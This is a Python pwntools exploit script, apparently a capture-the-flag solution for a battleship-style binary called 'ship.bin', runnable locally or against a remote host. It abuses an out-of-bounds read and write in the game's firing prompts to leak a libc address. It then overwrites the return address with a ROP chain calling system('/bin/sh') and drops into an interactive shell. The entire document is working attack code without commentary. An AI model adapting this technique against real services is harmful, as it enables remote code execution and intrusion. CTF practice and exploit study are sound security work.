from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./ship.bin_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6", checksec=False)
_arch = 64

context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _str(x):
    return str(x).encode()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _fire(i, j, _char):
    _sendline(b'Enter the row (0-9, a-f) >>> ', _str(i))
    _sendline(b'Enter the column (0-9, a-f) >>> ', _str(j))
    _sendline(b'Custom (C) >>> ', b'C')
    _sendline(b'ASCII character >>> ', _char)

def _write(_data):
    for i in range(len(_data)):
        _fire(0x21, 8 + i, _data[i].to_bytes(1, 'little'))

def _leak(i, j, _len):
    _ret = ''
    for k in range(_len):
        _fire(i, j + k, b'a')
        chall.recvuntil(b'from ')
        _ret = chall.recv(2).decode() + _ret
    return int(_ret, 16)

def main():
    libc.address = _leak(0x21, 8, 6) - 0x2a1ca
    print(hex(libc.address))
    _pop_rdi = libc.address + 0x10f75b    # pop rdi ; ret
    payload = p(_pop_rdi) + p(next(libc.search(b'/bin/sh'))) + p(_pop_rdi + 1) + p(libc.sym['system'])
    #write to the return address
    _write(payload)
    #make it true to return
    _fire(0x20, 12, b'9')
    check()

if __name__ == "__main__":
    main()
